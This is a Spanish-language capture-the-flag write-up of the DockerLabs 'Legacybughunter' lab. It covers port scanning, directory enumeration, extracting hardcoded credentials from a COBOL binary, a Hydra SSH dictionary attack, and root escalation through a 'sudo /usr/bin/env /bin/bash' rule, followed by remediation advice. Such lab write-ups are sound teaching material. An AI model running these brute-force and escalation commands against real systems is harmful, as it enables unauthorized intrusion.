# Legacybughunter — DockerLabs (Fácil)

> Writeup de resolución de la máquina **Legacybughunter** de [DockerLabs](https://dockerlabs.es), plataforma creada por **Mario Álvarez Fernández** («El Pingüino de Mario»).
>
> Laboratorio deliberadamente vulnerable, desplegado en local con Docker y resuelto en un entorno controlado con fines educativos.

| Campo | Detalle |
| :--- | :--- |
| **Máquina** | Legacybughunter |
| **Plataforma** | [DockerLabs](https://dockerlabs.es) |
| **Dificultad** | Fácil |
| **Sistema operativo** | Linux — Ubuntu 22.04.5 LTS (contenedor Docker) |
| **IP objetivo** | `172.17.0.2` |
| **Fecha de resolución** | 28–29 de diciembre de 2026 |
| **Autor del writeup** | hormando06 |
| **Estado** | Comprometida: acceso inicial como `legacy` y escalada a `root` |
| **Técnicas** | Enumeración web, análisis de binarios, COBOL/GnuCOBOL, fuerza bruta SSH con diccionario personalizado, post-explotación, escalada de privilegios con `sudo` y GTFOBins |

---

## Resumen ejecutivo

La máquina expone únicamente dos servicios: **SSH (22/tcp)** y **HTTP (80/tcp)**. La web es una portada temática de *Tron* con el título «LEGACY» y una frase que invita a buscar archivos ocultos. Un análisis de la imagen con ExifTool no aporta nada al camino de resolución, pero la enumeración de directorios con **Gobuster** descubre el archivo `/legacy`, un ejecutable compilado en **COBOL** con GnuCOBOL que contiene credenciales y la flag embebidas como texto plano.

El binario solo acepta `hacker:hacker`, pero esas credenciales no sirven para SSH. La pista real es el **patrón** `usuario = contraseña`. Con un diccionario propio basado en personajes de *Tron* (`tron.txt`) y **Hydra** se obtienen dos credenciales válidas: `legacy:legacy` y `flynn:flynn`. El acceso SSH como `legacy` permite enumerar archivos ocultos del home y descubrir que `sudo` permite ejecutar `/usr/bin/env` como root sin contraseña. La escalada es directa con `sudo /usr/bin/env /bin/bash`, obteniendo una shell de root y acceso a los directorios de los tres usuarios: `flynn`, `legacy` y `tron`.

```mermaid
flowchart LR
    A["Despliegue DockerLabs<br/>172.17.0.2"] --> B["Nmap<br/>22/SSH · 80/HTTP"]
    B --> C["Web LEGACY<br/>imagen Tron + pista 'hacker'"]
    C --> D["Gobuster<br/>/legacy (binario)"]
    D --> E["strings + libcob4t64<br/>GnuCOBOL"]
    E --> F["./legacy<br/>hacker:hacker → flag"]
    F --> G["Hydra + tron.txt<br/>legacy:legacy · flynn:flynn"]
    G --> H["SSH legacy<br/>archivos ocultos"]
    H --> I["sudo -l<br/>NOPASSWD /usr/bin/env"]
    I --> J["Root<br/>/home: flynn, legacy, tron"]
```

### Herramientas utilizadas

| Herramienta | Versión observada | Uso en la máquina |
| :--- | :---: | :--- |
| **Nmap** | 7.993 | Escaneo completo de puertos TCP y detección de versiones/servicios con scripts por defecto |
| **Gobuster** | 3.8.2 | Fuerza bruta de directorios y archivos con `common.txt`; descubrimiento de `/legacy` |
| **wget** | — | Descarga de la imagen de la portada para inspeccionarla fuera del navegador |
| **ExifTool** | 13.55 | Lectura de metadatos de `legacy.png`; búsqueda inicial de información oculta |
| **file / strings** | binutils | Identificación del ejecutable y extracción de cadenas imprimibles del binario |
| **GnuCOBOL runtime** | `libcob4t64` (runtime 3.1.2) | Dependencia necesaria para ejecutar el binario COBOL `legacy` |
| **Hydra** | 9.9 | Ataque de diccionario contra SSH con usuario y contraseña del mismo listado |
| **OpenSSH** | — | Acceso remoto a la máquina con `legacy:legacy` |
| **Bash / coreutils / sudo** | — | Enumeración local, análisis de archivos ocultos y escalada de privilegios |

### Conceptos trabajados

- Metodología de pentesting por fases: reconocimiento, enumeración, explotación, post-explotación y escalada.
- Escaneo TCP `SYN` (`-sS`), descubrimiento de versiones (`-sV`), scripts NSE por defecto (`-sC`) y formatos de salida de Nmap.
- Enumeración de contenido web y códigos de estado HTTP (`200`, `403`, `404`).
- Metadatos de imágenes frente a esteganografía: ExifTool como primer análisis.
- Binarios ELF, dependencias dinámicas, `strings` y exposición de secretos embebidos.
- COBOL y GnuCOBOL: lenguaje, compilación, runtime `libcob` y simbolismo en el binario.
- Fuerza bruta online con Hydra, diccionarios personalizados y reutilización de contraseñas.
- Archivos ocultos en Linux, scripts de Bash y enumeración local.
- Reglas de `sudo`, `NOPASSWD`, abuso de `/usr/bin/env` y GTFOBins.

---

## 1. Despliegue de la máquina

La máquina se despliega desde el directorio del laboratorio con el script oficial de DockerLabs:

```bash
bash auto_deploy.sh legacybughunter.tar
```

El script levanta el contenedor y muestra la IP asignada:

```text
Máquina desplegada, su dirección IP es --> 172.17.0.2
Presiona Ctrl+C cuando termines con la máquina para eliminarla
```

![Despliegue de Legacybughunter con auto_deploy.sh](05-evidence/01-despliegue-dockerlabs.png)

Directorio de trabajo del laboratorio, con las carpetas `scan`, `content` y `exploit` utilizadas durante la resolución:

![Estructura de trabajo del laboratorio](05-evidence/02-estructura-de-trabajo.png)

> **Nota:** `172.17.0.2` es una IP privada del rango por defecto de Docker en el equipo local; solo es accesible desde la red del laboratorio.

---

## 2. Reconocimiento con Nmap

### 2.1 Escaneo completo de puertos TCP

Primero se buscó la superficie de red con un escaneo de todos los puertos TCP, salida normal a archivo `target`:

```bash
nmap -p- --open --min-rate 5000 -sS -n -Pn -oN target 172.17.0.2
```

Salida (`01-recon/nmap-target.txt`):

```text
# Nmap 7.993 scan initiated Mon Dec 28 21:02:57 2026 as: /usr/lib/nmap/nmap -p- --open --min-rate 5000 -sS -n -Pn -oN target 172.17.0.2
Nmap scan report for 172.17.0.2
Host is up (0.0000030s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
MAC Address: 86:8B:A6:40:73:C0 (Unknown)

# Nmap done at Mon Dec 28 21:02:58 2026 -- 1 IP address (1 host up) scanned in 0.69 seconds
```

![Nmap: escaneo completo de puertos TCP](05-evidence/03-nmap-target.png)

**Lectura de los parámetros:**

| Opción | Significado |
| :--- | :--- |
| `-p-` | Escanea los 65 535 puertos TCP, no solo los 1 000 más comunes |
| `--open` | Muestra únicamente los puertos abiertos |
| `--min-rate 5000` | Envía como mínimo ~5 000 paquetes por segundo; acelera el barrido en una red local fiable |
| `-sS` | TCP SYN scan («half-open»): envía SYN y no completa el handshake; requiere privilegios de root |
| `-n` | No realiza resolución DNS inversa, evitando esperas innecesarias |
| `-Pn` | No hace descubrimiento de hosts; asume que el objetivo está activo |
| `-oN target` | Guarda la salida en formato normal y legible en el archivo `target` |

Resultado: **dos puertos abiertos**, `22/tcp` (SSH) y `80/tcp` (HTTP). Al ser un contenedor local, el escaneo completo tarda menos de un segundo.

> **Nota didáctica:** `--min-rate` acelera mucho el escaneo, pero puede saturar enlaces lentos o disparar alertas de IDS. En un entorno real conviene ajustarlo y, si solo se buscan servicios rápidos, empezar por los puertos más comunes. La opción `-T` regula la plantilla de tiempos (`-T0` a `-T5`); `-T4` es un buen equilibrio en redes locales.

### 2.2 Detección de versiones y scripts por defecto

Sobre los dos puertos abiertos se lanzó un escaneo más profundo con detección de versiones y scripts NSE por defecto, guardado en formato grepable en `objet`:

```bash
nmap -sCV -p22,80 -oG objet 172.17.0.2
```

Salida (`01-recon/nmap-objet.txt`):

```text
# Nmap 7.993 scan initiated Tue Dec 29 00:04:46 2026 as: /usr/lib/nmap/nmap -sCV -p22,80 -oG objet 172.17.0.2
Host: 172.17.0.2 (172.17.0.2)	Status: Up
Host: 172.17.0.2 (172.17.0.2)	Ports: 22/open/tcp//ssh//OpenSSH 8.9p1 Ubuntu 3ubuntu0.18 (Ubuntu Linux; protocol 2.0)/, 80/open/tcp//http//Apache httpd 2.4.52 ((Ubuntu))/
# Nmap done at Tue Dec 29 00:04:53 2026 -- 1 IP address (1 host up) scanned in 7.53 seconds
```

![Nmap: detección de versiones y scripts por defecto](05-evidence/04-nmap-objet.png)

| Puerto | Estado | Servicio | Versión detectada |
| :---: | :---: | :--- | :--- |
| `22/tcp` | open | SSH | OpenSSH 8.9p1 Ubuntu 3ubuntu0.18 (Ubuntu Linux; protocol 2.0) |
| `80/tcp` | open | HTTP | Apache httpd 2.4.52 (Ubuntu) |

**Lectura de los parámetros:**

- `-sC`: ejecuta el conjunto de scripts NSE por defecto (banners, títulos HTTP, información básica de servicios).
- `-sV`: sondea los servicios para determinar versión y producto.
- `-sCV` es la forma abreviada de combinar `-sC` y `-sV`.
- `-oG objet`: salida «grepable», útil para filtrar con `grep`; el archivo quedó con el nombre `objet`.

Con la versión de Apache y OpenSSH no aparece un CVE trivial de explotación directa; el camino prometedor es la **aplicación web del puerto 80**. SSH queda como posible vía de acceso inicial si se consiguen credenciales.

---

## 3. Enumeración web

### 3.1 Portada «LEGACY»

Al visitar `http://172.17.0.2` se ve una página de una sola imagen, sin formulario de login real, con estética de *Tron*: una moto de luz, el título **LEGACY** y el texto:

> «todos los archivos estan ocultos hacker ninguno sistema es seguro»

![Portada web LEGACY](05-evidence/06-web-legacy.png)

Dos pistas claras:

1. **«todos los archivos están ocultos»** → hay que enumerar contenido más allá de `index.html`.
2. **«hacker»** → palabra que reaparecerá en el binario y en el reto de Bash.

No hay un formulario de autenticación tradicional; la página es una imagen con texto. Por eso el siguiente paso no es atacar un login, sino buscar recursos y archivos no enlazados.

### 3.2 Descarga de la imagen y análisis con ExifTool

Se descargó la imagen de la portada con `wget` (el archivo analizado es `legacy.png`, de 1400×768 px y ~1385 kB) y se revisaron sus metadatos con ExifTool:

```bash
wget http://172.17.0.2/legacy.png
exiftool legacy.png
```

Salida relevante (resumen en `02-enumeration/exiftool-resumen.txt`):

```text
ExifTool Version Number         : 13.55
File Name                       : legacy.png
File Size                       : 1385 kB
File Type                       : PNG
MIME Type                       : image/png
Image Width                     : 1400
Image Height                    : 768
Bit Depth                       : 8
Color Type                      : RGB
Compression                     : Deflate/Inflate
Raw Profile Type App 1          : (Binary data 12329 bytes, use -b option to extract)
Datecreate                      : 2026-10-30T23:08:18+00:00
Datemodify                      : 2026-10-30T23:08:18+00:00
Datetimestamp                   : 2026-10-30T23:08:18+00:00
Exif Byte Order                 : Big-endian (Motorola, MM)
Image Size                      : 1400x768
Megapixels                      : 1.1
```

![Análisis de metadatos con ExifTool](05-evidence/07-exiftool.png)

**Resultado:** los metadatos son los habituales de una imagen PNG (dimensiones, perfil de color, fechas). No aparece una flag, una contraseña ni un comentario oculto. El campo `Raw Profile Type App 1` indica que hay un bloque de datos binarios incrustado en el PNG, pero no aportó nada al camino de resolución.

> **Concepto — metadatos vs. esteganografía:** ExifTool lee metadatos (EXIF, XMP, IPTC, perfiles ICC, etc.). Una imagen también puede ocultar información en los bits menos significativos de los píxeles o en chunks PNG personalizados; analizar metadatos es solo el primer paso. En esta máquina la hipótesis de esteganografía no prosperó y un resultado negativo también es información: toca pivotar a la enumeración de archivos del servidor.

### 3.3 Enumeración de directorios y archivos con Gobuster

Como la web sugiere que «todos los archivos están ocultos», se ejecutó **Gobuster** en modo directorios con el diccionario `common.txt` de `dirb`:

```bash
gobuster dir -u http://172.17.0.2 -w /usr/share/wordlists/dirb/common.txt
```

Salida (`02-enumeration/gobuster-scan_file.txt`):

```text
===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://172.17.0.2
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/dirb/common.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8.2
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
.hta                 (Status: 403) [Size: 275]
.htpasswd            (Status: 403) [Size: 275]
.htaccess            (Status: 403) [Size: 275]
index.html           (Status: 200) [Size: 590]
legacy               (Status: 200) [Size: 78192]
server-status        (Status: 403) [Size: 275]
===============================================================
Finished
===============================================================
```

![Enumeración de directorios con Gobuster](05-evidence/05-gobuster.png)

| Recurso | Código | Tamaño | Interpretación |
| :--- | :---: | :---: | :--- |
| `.hta`, `.htpasswd`, `.htaccess` | 403 | 275 B | Existen o están protegidos, pero el servidor niega el acceso; no son vectores directos |
| `index.html` | 200 | 590 B | Portada que ya se había visto |
| **`legacy`** | **200** | **78 192 B** | Archivo accesible y grande; al pedirlo se descarga, es el hallazgo clave |
| `server-status` | 403 | 275 B | Módulo de estado de Apache protegido; no accesible |

**Conceptos:**

- **Enumeración de contenido (content discovery / dir busting):** probar nombres de rutas y archivos de un diccionario contra el servidor y filtrar por código de estado y tamaño.
- **403 ≠ 404:** un `404` significa que el recurso no existe; un `403` indica que existe (o que la regla de Apache lo oculta) pero no tenemos permiso. Un `403` no suele ser explotable por sí solo, pero confirma la existencia de la ruta.
- **`200` con tamaño anómalo:** `legacy` pesa ~78 KB frente a los 590 bytes de `index.html`; es un archivo descargable, no una página HTML normal.
- La página decía que los archivos estaban «ocultos», y efectivamente no había enlace a `/legacy` en el HTML: había que descubrirlo por fuerza bruta de rutas.

Se descargó el archivo:

```bash
wget http://172.17.0.2/legacy
```

Al inspeccionarlo se comprobó que era un **ejecutable ELF de 64 bits** (un binario compilado), no un directorio ni un script de texto. El archivo se guardó en la carpeta `content` del laboratorio.

---

## 4. Análisis del binario `legacy` y COBOL

### 4.1 Dependencia de runtime y ejecución

Al intentar ejecutar `./legacy`, el sistema pide el runtime de GnuCOBOL. Se instaló el paquete de librería `libcob4t64` con `apt`:

```bash
sudo apt install libcob4t64
```

![Instalación de la librería libcob4t64](05-evidence/08-instalacion-libcob.png)

Después se ejecutó el binario:

```bash
./legacy
```

Interfaz observada:

```text
=========================================
                LEGACY
=========================================
Username: hacker
Password: hacker

[+] Esta historia continua.
Flag: DL{ningun sistema es seguro}
```

![Ejecución de ./legacy con hacker:hacker](05-evidence/09-ejecucion-legacy.png)

Con otras credenciales, por ejemplo `legacy:legacy`, el programa responde:

```text
[-] ACCESO DENEGADO.
```

**Qué significa esto:**

- El binario es un **login simulado en consola**: lee usuario y contraseña, los compara con valores embebidos y, si coinciden con `hacker` / `hacker`, muestra la flag.
- La credencial `hacker:hacker` funciona en el binario, pero **no es la credencial del sistema**; probarla contra SSH falla. El binario no autentica contra `/etc/shadow` ni contra el servicio SSH.
- Aun así, el binario da una pista de diseño: las credenciales son **el mismo valor para usuario y contraseña**.

### 4.2 `strings`: qué se puede ver en un binario compilado

Para inspeccionar el ejecutable sin ingeniería inversa pesada se usó `strings`, que extrae las cadenas de texto imprimibles:

```bash
strings legacy | head -n 50
```

Salida (`02-enumeration/strings-legacy.txt`):

```text
/lib64/ld-linux-x86-64.so.2
__gmon_start__
_ITM_deregisterTMCloneTable
_ITM_registerTMCloneTable
cob_set_cancel
cob_fatal_error
cob_check_version
cob_module_global_enter
cob_init
cob_display
cob_stop_run
cob_accept
cob_cmp
__cxa_finalize
__libc_start_main
memset
__stack_chk_fail
libcob.so.4
libcob.so.6
libc.so.6
_edata
_IO_stdin_used
__data_start
_end
__bss_start
GLIBC_2.4
GLIBC_2.34
GLIBC_2.2.5
PTE1
u+UH
@}.HH
=========================================
                LEGACY
=========================================
Username:
Password:
hacker
[+] Esta historia continua.
Flag: DL{ningun sistema es seguro}
[-] ACCESO DENEGADO.
3.1.2
/tmp/legacy.cbl
REDJOHN-LOGIN
Oct 31 2026 00:06:08
...
```

![Extracción de cadenas con strings](05-evidence/10-strings-legacy.png)

**Hallazgos clave en las cadenas:**

| Cadena | Significado |
| :--- | :--- |
| `cob_set_cancel`, `cob_display`, `cob_accept`, `cob_cmp`, `cob_init`, `cob_stop_run` | Símbolos de la librería/runtime de GnuCOBOL: el programa está compilado en COBOL |
| `libcob.so.4`, `libcob.so.6` | Dependencia dinámica del runtime de GnuCOBOL (`libcob`) |
| `3.1.2` | Versión de GnuCOBOL visible en el binario |
| `/tmp/legacy.cbl` | Ruta del código fuente COBOL durante la compilación; quedó incrustada como metadato |
| `REDJOHN-LOGIN` | `PROGRAM-ID` del programa COBOL |
| `hacker` | Credencial hardcodeada (usuario y contraseña) |
| `Flag: DL{ningun sistema es seguro}` | Flag del laboratorio embebida como literal |
| `Oct 31 2026 00:06:08`, `GCC: (Ubuntu 11.4.0-1ubuntu1~22.04.3)` | Fecha de compilación y compilador usados |

> **Concepto — `strings`:** muestra secuencias de caracteres imprimibles presentes en el archivo. No recupera la lógica del programa, pero es muy útil para detectar credenciales, rutas, URLs, mensajes de error, nombres de funciones y tecnologías. En este caso, al estar las credenciales y la flag como literales, `strings` fue suficiente para identificar el patrón y el secreto sin descompilar.

### 4.3 ¿Qué es COBOL? Contexto didáctico

**COBOL** (*Common Business-Oriented Language*) es un lenguaje de programación de propósito general orientado a negocios, creado en **1959** en el contexto del proyecto CODASYL y con influencia de **Grace Hopper** y su trabajo en compiladores. Está diseñado para procesar datos comerciales y administrativos: nóminas, contabilidad, seguros, banca, inventarios y sistemas de gobierno. Sigue presente en mainframes y sistemas críticos, y por eso se estudia en auditoría y migración de sistemas heredados (*legacy*).

Características que lo hacen particular:

- **Sintaxis verbal y en inglés**, pensada para ser legible por personal de negocio: `IF`, `DISPLAY`, `ACCEPT`, `MOVE`, `PERFORM`.
- **Estructura en divisiones**: `IDENTIFICATION DIVISION`, `ENVIRONMENT DIVISION`, `DATA DIVISION` y `PROCEDURE DIVISION`.
- **Orientado a registros y archivos**, no a la programación moderna de objetos o web.
- Se **compila** a código máquina (o a C y luego a ELF con GnuCOBOL), por lo que el resultado es un binario nativo como cualquier programa en C.

**GnuCOBOL** es la implementación libre y open source: el compilador `cobc` traduce el fuente `.cbl` a C, que luego se compila con GCC a un ejecutable ELF. Ese ejecutable necesita el runtime **`libcob`** (paquete `libcob4t64` en Kali/Debian recientes; en otras versiones puede aparecer como `libcob4`). Sin la librería, el binario falla al cargar `libcob.so.*`.

Un ejemplo **ilustrativo** (no es el código original de la máquina) de la lógica que se deduce del binario:

```cobol
IDENTIFICATION DIVISION.
PROGRAM-ID. REDJOHN-LOGIN.

DATA DIVISION.
WORKING-STORAGE SECTION.
01 WS-USER PIC X(20).
01 WS-PASS PIC X(20).

PROCEDURE DIVISION.
    DISPLAY "========================================="
    DISPLAY "                LEGACY"
    DISPLAY "========================================="
    DISPLAY "Username: " WITH NO ADVANCING
    ACCEPT WS-USER
    DISPLAY "Password: " WITH NO ADVANCING
    ACCEPT WS-PASS

    IF WS-USER = "hacker" AND WS-PASS = "hacker"
        DISPLAY "[+] Esta historia continua."
        DISPLAY "Flag: DL{ningun sistema es seguro}"
    ELSE
        DISPLAY "[-] ACCESO DENEGADO."
    END-IF.
    STOP RUN.
```

**Por qué es relevante para seguridad:**

- Las credenciales y secretos **hardcodeados en el código fuente** terminan como literales en el binario y se recuperan con `strings`; ofuscarlos no es una solución real.
- Los metadatos de compilación (`/tmp/legacy.cbl`, `PROGRAM-ID`, versión del compilador, fecha) revelan información sobre cómo se construyó el programa.
- El binario es un ejemplo de **legacy code**: tecnología antigua pero aún ejecutable y, a menudo, fuera del radar de los controles modernos.

---

## 5. Explotación: diccionario personalizado, Hydra y SSH

### 5.1 Del binario a la hipótesis de credenciales

El binario acepta `hacker:hacker`; sin embargo, al probar esas credenciales en SSH el acceso es rechazado. El binario no es un gestor de usuarios del sistema: su login es una simulación. La pista útil no es el literal `hacker`, sino el **patrón** observado: el usuario y la contraseña son el mismo valor.

Como la web y el binario giran alrededor de *Tron*, se construyó un pequeño diccionario con nombres de personajes y términos de la película y su entorno. Cada línea se usaría tanto como usuario como contraseña:

```text
kevin
alan
ed
lora
walter
crom
jarvis
hacker
legacy
flynn
```

![Diccionario personalizado tron.txt](05-evidence/11-wordlist-tron.png)

**Concepto — diccionario dirigido (targeted wordlist):** en lugar de lanzar un ataque con un diccionario genérico enorme, se aprovecha el contexto (temática de la máquina, nombres de personajes, palabras de la web, nombre del binario) para crear una lista corta y específica. Es más rápido, más discreto y más probable que acierte. Aquí los términos incluyen:

- **Kevin Flynn**, **Alan Bradley**, **Ed Dillinger**, **Lora Baines**, **Walter Gibbs**, **Crom**, **Jarvis**: personajes/actores del universo *Tron*.
- `hacker`: palabra visible en la web y en el binario.
- `legacy`: nombre de la máquina, del binario y del título de la web.
- `flynn`: apellido del protagonista.

### 5.2 Fuerza bruta SSH con Hydra

Se lanzó Hydra contra el servicio SSH usando el mismo listado para usuarios (`-L`) y contraseñas (`-P`), con 4 tareas concurrentes y guardando la salida en el archivo `exploit`:

```bash
hydra -L tron.txt -P tron.txt ssh://172.17.0.2 -t 4 > exploit
```

Resultado (`03-exploitation/hydra-exploit.txt`):

```text
Hydra v9.9 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2026-12-29 12:26:40
[DATA] max 4 tasks per 1 server, overall 4 tasks, 100 login tries (1:1/p:10), ~25 tries per task
[DATA] attacking ssh://172.17.0.2:22/
[22][ssh] host: 172.17.0.2   login: legacy   password: legacy
[STATUS] 91.00 tries/min, 91 tries in 00:01h, 9 to do in 00:01h, 4 active
[22][ssh] host: 172.17.0.2   login: flynn   password: flynn
1 of 1 target successfully completed, 2 valid passwords found
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2026-12-29 12:27:50
```

![Ataque de diccionario SSH con Hydra](05-evidence/12-hydra-ssh.png)

**Lectura de los parámetros:**

| Opción | Significado |
| :--- | :--- |
| `-L tron.txt` | Lista de **usuarios** (cada línea es un nombre de usuario) |
| `-P tron.txt` | Lista de **contraseñas** (cada línea es una contraseña) |
| `ssh://172.17.0.2` | Protocolo y objetivo; el módulo SSH usa el puerto 22 por defecto |
| `-t 4` | Cuatro tareas paralelas por servidor |
| `> exploit` | Redirige la salida al archivo `exploit` |

**Resultado:** 100 combinaciones probadas (10 usuarios × 10 contraseñas) y **dos credenciales válidas**:

| Usuario | Contraseña | Servicio |
| :--- | :--- | :--- |
| `legacy` | `legacy` | SSH |
| `flynn` | `flynn` | SSH |

> **Detalles didácticos:**
> - Hydra genera un archivo `hydra.restore` para poder reanudar un ataque interrumpido; se veía en el directorio de trabajo. Puede eliminarse al terminar.
> - `-t 4` limita la concurrencia para no saturar el servicio ni disparar bloqueos; en SSH conviene ser conservador. En un entorno real, además, habría que considerar lockout, `fail2ban`, límites de conexiones y monitorización.
> - Usar `>` sobrescribe el archivo de salida; `| tee exploit` permite ver el progreso y guardarlo a la vez.
> - Solo se deben ejecutar este tipo de ataques contra sistemas propios o con autorización escrita.

### 5.3 Acceso SSH

Se eligió el usuario `legacy` (ambas credenciales funcionan, pero `legacy` es el usuario que posteriormente permite la escalada por `sudo`):

```bash
ssh legacy@172.17.0.2 -p 22
```

Al introducir la contraseña `legacy` se obtiene una shell:

```text
Welcome to Ubuntu 22.04.5 LTS (GNU/Linux 7.3.7+kali3-amd64 x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/pro

This system has been minimized by removing packages and content that are
not required on a system that users do not log into.

To restore this content, you can run the 'unminimize' command.
legacy@d4bbacd1683b:~$
```

![Acceso SSH como legacy](05-evidence/13-ssh-legacy.png)

**Observaciones:**

- El prompt muestra el hostname `d4bbacd1683b`, un identificador típico de **contenedor Docker**. Es coherente con DockerLabs: la «máquina» es un contenedor, no una VM completa.
- El kernel mostrado (`7.3.7+kali3-amd64`) corresponde al host que ejecuta Docker; los contenedores comparten el kernel del anfitrión.
- El acceso inicial es como usuario sin privilegios (`legacy`), no como root.

---

## 6. Post-explotación y enumeración local

### 6.1 Identidad y archivos ocultos

Primero se confirmó el usuario y se listó el home incluyendo archivos ocultos:

```bash
whoami
ls -la
```

Resultado:

```text
legacy
.bash_logout  .bashrc  .cache  .desconectate.txt  .profile  .reto_cyber.sh
```

![Enumeración local y sudo -l](05-evidence/14-enumeracion-local-sudo-l.png)

Además de los archivos de configuración habituales de Bash (`.bashrc`, `.profile`, `.bash_logout`), aparecen dos archivos ocultos creados para el reto:

| Archivo | Contenido observado | Interpretación |
| :--- | :--- | :--- |
| `.desconectate.txt` | Mensaje que invita a «desconectarse» / salir del sistema, como la premisa de Kevin Flynn de aislarse antes de permitir que su creación escape al mundo real | Pista narrativa temática de *Tron*; no aporta un vector técnico directo |
| `.reto_cyber.sh` | Script de Bash con un reto interactivo: pregunta cuántos puertos abiertos tiene la máquina (respuesta: 2) y si eres «hacker» o «cracker»; con `hacker` asocia el acceso a root y con `cracker` lo niega. Incluye temporizador y contraseña | Reto temático en Bash; la escalada real documentada aquí es la regla de `sudo` sobre `/usr/bin/env` |

**Concepto — archivos ocultos en Linux:** cualquier archivo cuyo nombre empiece por `.` no se muestra con `ls` normal; hay que usar `ls -la` o `ls -A`. En post-explotación es básico revisar el home, `/tmp`, `/var`, scripts, historiales y archivos de configuración. Leer un script antes de ejecutarlo también es una buena práctica: nunca se debe ejecutar un archivo desconocido sin revisar su contenido.

> **Sobre «hacker» vs. «cracker»:** en el contexto del laboratorio, el reto usa «hacker» en sentido ético/constructivo y «cracker» para quien rompe la seguridad sin autorización. Es una distinción conceptual habitual en formación; en la práctica profesional se habla de pruebas autorizadas y no autorizadas, y de actor malicioso cuando corresponde.

### 6.2 Enumeración de usuarios del sistema

También se revisó `/etc/passwd` para identificar cuentas locales. Además de las cuentas de sistema habituales, los usuarios con directorio en `/home` son:

- `flynn`
- `legacy`
- `tron`

Esto se confirmó después, ya como root, al listar `/home`.

---

## 7. Escalada de privilegios a root

### 7.1 `sudo -l`: reglas de sudo del usuario `legacy`

El comando clave en la enumeración local es:

```bash
sudo -l
```

Salida (`04-privesc/sudo-l.txt`):

```text
Matching Defaults entries for legacy on d4bbacd1683b:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin, use_pty

User legacy may run the following commands on d4bbacd1683b:
    (ALL) NOPASSWD: /usr/bin/env
```

**Lectura:**

- `sudo -l` lista los comandos que el usuario actual puede ejecutar con `sudo` (normalmente como root).
- `(ALL)` indica que la regla aplica a cualquier usuario destino, incluido `root`.
- `NOPASSWD` significa que no se solicita la contraseña de `legacy` para ejecutar el comando.
- El comando permitido es `/usr/bin/env`, una utilidad que ejecuta otro programa con un entorno modificado.

Esto es una **configuración peligrosa**: si `env` puede ejecutarse como root, se puede usar para lanzar una shell arbitraria como root.

### 7.2 Abuso de `/usr/bin/env` (GTFOBins)

Se ejecutó:

```bash
sudo /usr/bin/env /bin/bash
```

`env` recibe `/bin/bash` como programa a ejecutar; como `sudo` lo ejecuta con privilegios de root, la Bash resultante es una shell de root:

```text
root@d4bbacd1683b:/home/legacy#
```

![Escalada a root con sudo /usr/bin/env /bin/bash](05-evidence/15-escalada-root.png)

**Por qué funciona:**

- `sudo /usr/bin/env /bin/bash` se interpreta como «ejecuta `/usr/bin/env` como root pasándole `/bin/bash` como argumento».
- `/usr/bin/env` ejecuta el comando recibido (`/bin/bash`) heredando los privilegios con los que se ejecutó `env`, es decir, root.
- No hace falta que `/bin/bash` esté en la lista de `sudoers`; la regla permite `env` y `env` permite ejecutar cualquier binario.

Este es un caso clásico recogido en **[GTFOBins](https://gtfobins.github.io/gtfobins/env/)** para el binario `env`:

```bash
sudo env /bin/sh
```

**Remediación:** eliminar la regla `NOPASSWD: /usr/bin/env`, evitar reglas `sudo` que permitan ejecutar intérpretes o utilidades que acepten comandos arbitrarios, aplicar mínimo privilegio y revisar los `sudoers` con herramientas como `sudo -l`, `visudo` y auditoría de configuración. Si se necesita que un usuario ejecute una tarea concreta como root, crear un wrapper con argumentos fijos y validados, no exponer `env`, `bash`, `python`, `perl`, `find`, `awk`, etc.

### 7.3 Enumeración como root y narrativa de la máquina

Ya como root se salió del home del usuario y se listó `/home`:

```bash
cd /home
ls
```

Resultado:

```text
flynn  legacy  tron
```

![Directorio /home con los tres usuarios](05-evidence/15-escalada-root.png)

En los directorios de los usuarios se encontraron mensajes temáticos que completan la historia de la máquina:

- **`flynn`**: «Creé el sistema perfecto». CLU expresa su fanatismo por eliminar cualquier error o imperfección en la red.
- **`tron`**: «Mundo imperfecto». Kevin reflexiona sobre la belleza de lo real frente a la fría y rígida utopía digital que intentó construir.
- **`legacy`**: home del usuario comprometido, con los archivos ocultos `.desconectate.txt` y `.reto_cyber.sh` descritos antes.

La narrativa de *Tron* (Flynn, CLU, Tron, Legacy) está presente en la web, en los nombres de usuario, en el binario COBOL y en los archivos ocultos. Es una máquina de nivel **Fácil** que combina pistas temáticas con malas prácticas reales: secretos embebidos en binarios, contraseñas débiles y reutilizadas, SSH con contraseña y una regla `sudo` insegura.

---

## 8. Vulnerabilidades y remediación

| # | Vulnerabilidad | Evidencia | Impacto | CWE | Remediación |
| :---: | :--- | :--- | :--- | :---: | :--- |
| 1 | **Binario con credenciales y flag embebidas expuesto en la web** (`/legacy`) | `gobuster` descubre `/legacy`; `strings` muestra `hacker` y la flag como literales | Cualquier visitante descarga el binario y obtiene la credencial y la flag sin autenticarse | [CWE-798](https://cwe.mitre.org/data/definitions/798.html), [CWE-200](https://cwe.mitre.org/data/definitions/200.html) | Eliminar el binario de la raíz web; nunca incluir secretos en artefactos entregados al cliente; usar variables de entorno o un gestor de secretos; revisar los artefactos en CI con escaneo de secretos |
| 2 | **Contraseñas débiles y reutilizadas (`usuario = contraseña`)** en `legacy` y `flynn` | Hydra obtiene `legacy:legacy` y `flynn:flynn` en 100 intentos | Fuerza bruta trivial y reutilización de credenciales | [CWE-521](https://cwe.mitre.org/data/definitions/521.html) | Política de contraseñas robusta, contraseñas únicas, MFA, prohibir que la contraseña coincida con el usuario y forzar cambio de credenciales por defecto |
